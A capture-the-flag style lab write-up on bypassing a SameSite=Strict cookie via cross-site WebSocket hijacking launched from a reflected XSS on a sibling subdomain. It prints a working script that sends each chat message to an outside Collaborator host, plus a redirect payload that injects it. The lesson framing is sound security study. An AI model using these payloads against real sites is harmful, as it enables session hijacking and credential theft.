# Lab 9 — CSRF: SameSite Strict bypass via sibling domain (CSWSH)

**Level:** Practitioner | **Status:** Solved

The most involved CSRF lab in the topic — a full **cross-site WebSocket hijacking (CSWSH)** attack against a `SameSite=Strict` session cookie. Goal: use the exploit server to exfiltrate the victim's chat history (containing their login credentials in plain text) to Burp Collaborator.

## Mechanism, step by step

1. The live-chat feature's WebSocket handshake (`GET /chat` with `Upgrade: websocket`) is authenticated purely by the session cookie, with no separate CSRF token — confirmed via Burp.
2. **SameSite is evaluated on "site" (the whole registrable domain), not per-subdomain "origin."** A vulnerability on a *different subdomain* of the same site is still same-site — a script running there carries the main domain's Strict cookie on a cross-subdomain request.
3. The sibling subdomain (`cms-<lab-id>.web-security-academy.net`) wasn't discoverable via any visible link anywhere in the app. Found via an `Access-Control-Allow-Origin` response header present on the main domain's own static resources — located using Burp's global search (across all traffic) for the literal string `Access-Control-Allow-Origin`.
4. That sibling domain's `/login` form has a simple, completely unfiltered reflected XSS in its `username` parameter — confirmed via both POST and a GET conversion in Repeater.

## Building the exploit

**CSWSH script**, self-tested directly in the sibling domain's own DevTools console (proving the handshake carries the session cookie when initiated from there):

```js
var ws = new WebSocket("wss://TARGET/chat");
ws.onopen = () => ws.send("READY");
ws.onmessage = (event) =>
  fetch("https://COLLABORATOR-ID.oastify.com", {
    method: "POST",
    mode: "no-cors",
    body: event.data,
  });
```

See [`tools/cswsh-poc.js`](../../tools/cswsh-poc.js) for the full commented version.

Then URL-encoded and embedded as the `username` value of a GET request to the sibling domain's `/login`, wrapped in a standard exploit-server redirect:

```html
<script>
  document.location = "https://cms-TARGET/login?username=<ENCODED-SCRIPT>&password=x";
</script>
```

Delivering this produced a Collaborator HTTP interaction with the real chat history, including the support bot handing over valid credentials after the victim asked "I forgot my password." Logged in with those credentials on the main lab domain to solve it.

## Debugging/process lessons

- A stray WebSocket self-test from the wrong page fails with a plain "can't establish a connection" browser-level error, not an auth-style rejection — always verify which origin a console script is actually running from (check the address bar).
- Firefox's DevTools console wipes all state (including requiring `allow pasting` again) on every page reload.
- Burp's Network-panel **"WS" filter button** (not typing "ws" into the text filter) is what actually isolates WebSocket traffic.
- The lab's own official Solution deliberately walks through an *expected first failure* (testing the raw script delivered cross-site, where the cookie does NOT attach) before the real sibling-domain bypass — an initial "doesn't work" result while following a solution's own steps can be the intended teaching moment, not a sign something's broken.

## Lesson

"SameSite" protects a *site* (registrable domain), not an *origin* — any subdomain compromise (XSS, in this case) anywhere on the same site can be leveraged to carry a Strict cookie across what looks, superficially, like a cross-origin boundary. Always map a target's full subdomain footprint (CORS headers, certificate transparency logs, DNS) before concluding SameSite=Strict is airtight.

---

[← Lab 8](./lab-08.md) · [All CSRF labs](./README.md) · [Lab 10 →](./lab-10.md)
